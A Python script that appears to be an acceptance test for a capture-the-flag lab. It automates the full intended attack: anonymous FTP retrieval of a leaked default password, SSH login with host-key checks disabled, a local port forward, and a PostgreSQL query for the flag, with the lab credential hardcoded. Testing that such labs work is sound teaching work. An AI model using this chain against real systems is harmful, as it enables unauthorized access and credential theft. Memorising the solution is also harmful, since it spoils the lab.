#!/usr/bin/env python3
"""Network-only Funnel acceptance: anonymous FTP -> SSH -> local tunnel -> PostgreSQL Flag."""
from __future__ import annotations
import ftplib, os, re, socket, subprocess, tempfile, time
from pathlib import Path

TARGET = os.environ.get("TARGET", "funnel-target")
EXPECTED = os.environ["EXPECTED_FLAG"]
SSH_USER = "christine"
SSH_PASSWORD = "funnel123#!#"
LOCAL_PORT = 15432

def run(command, *, timeout=20, check=True):
    return subprocess.run(command, text=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                          timeout=timeout, check=check)

def ftp_retrieve(name):
    with ftplib.FTP() as ftp:
        ftp.connect(TARGET, 21, timeout=10)
        ftp.login()
        ftp.cwd("mail_backup")
        chunks = []
        ftp.retrbinary(f"RETR {name}", chunks.append)
        ftp.quit()
        return b"".join(chunks)

def wait_for_tunnel():
    deadline = time.monotonic() + 15
    while time.monotonic() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", LOCAL_PORT), timeout=1):
                return
        except OSError:
            time.sleep(0.25)
    raise TimeoutError("SSH local forwarding did not expose PostgreSQL")

def main():
    print("== Anonymous FTP reconnaissance ==")
    with ftplib.FTP() as ftp:
        ftp.connect(TARGET, 21, timeout=10)
        assert ftp.login().startswith("230"), "anonymous FTP login failed"
        listing = []
        ftp.retrlines("LIST", listing.append)
        assert any("mail_backup" in line for line in listing), listing
        ftp.cwd("mail_backup")
        names = ftp.nlst()
        assert "welcome_28112022" in names and "password_policy.pdf" in names, names
    print("PASS: anonymous FTP exposes the backup directory and two files")

    email = ftp_retrieve("welcome_28112022").decode("utf-8", "replace")
    assert "christine@funnel.htb" in email
    assert "optimus@funnel.htb" in email and "maria@funnel.htb" in email
    with tempfile.TemporaryDirectory(prefix="funnel-accept-") as tmp:
        pdf_path = Path(tmp) / "password_policy.pdf"
        pdf_path.write_bytes(ftp_retrieve("password_policy.pdf"))
        pdf_text = run(["pdftotext", str(pdf_path), "-"]).stdout
        match = re.search(r"Default password for new starters:\s*(\S+)", pdf_text)
        assert match, f"password policy did not expose the default credential: {pdf_text!r}"
        password = match.group(1)
        assert password == SSH_PASSWORD
    print("PASS: FTP email and PDF reveal the SSH account and default password")

    print("== SSH authentication and local port forwarding ==")
    ssh_base = ["sshpass", "-p", password, "ssh", "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=5", "-o", "LogLevel=ERROR"]
    identity = run(ssh_base + [f"{SSH_USER}@{TARGET}", "id"]).stdout
    assert re.search(r"uid=\d+\(christine\)", identity), identity
    print("PASS: recovered credential authenticates to the real OpenSSH service")

    tunnel = subprocess.Popen(ssh_base + ["-f", "-N", "-o", "ExitOnForwardFailure=yes",
        "-L", f"127.0.0.1:{LOCAL_PORT}:127.0.0.1:5432", f"{SSH_USER}@{TARGET}"],
        stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
    try:
        wait_for_tunnel()
        print("PASS: SSH -L forwards the AttackBox loopback port to target-local PostgreSQL")
        env = os.environ.copy()
        env["PGPASSWORD"] = password
        result = subprocess.run(["psql", "-X", "-v", "ON_ERROR_STOP=1", "-h", "127.0.0.1",
            "-p", str(LOCAL_PORT), "-U", SSH_USER, "-d", "secrets", "-Atc",
            "SELECT value FROM public.flag"], env=env, text=True, stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT, timeout=15, check=True)
        actual = result.stdout.strip()
        assert actual == EXPECTED, f"database Flag mismatch: {actual!r}"
        print("PASS: PostgreSQL returns the exact CI-generated Flag through the SSH tunnel")
        print("Funnel single-instance FTP -> SSH -> PostgreSQL E2E: PASS")
    finally:
        tunnel.terminate()
        try:
            tunnel.wait(timeout=3)
        except subprocess.TimeoutExpired:
            tunnel.kill()
            tunnel.wait(timeout=3)

if __name__ == "__main__":
    main()
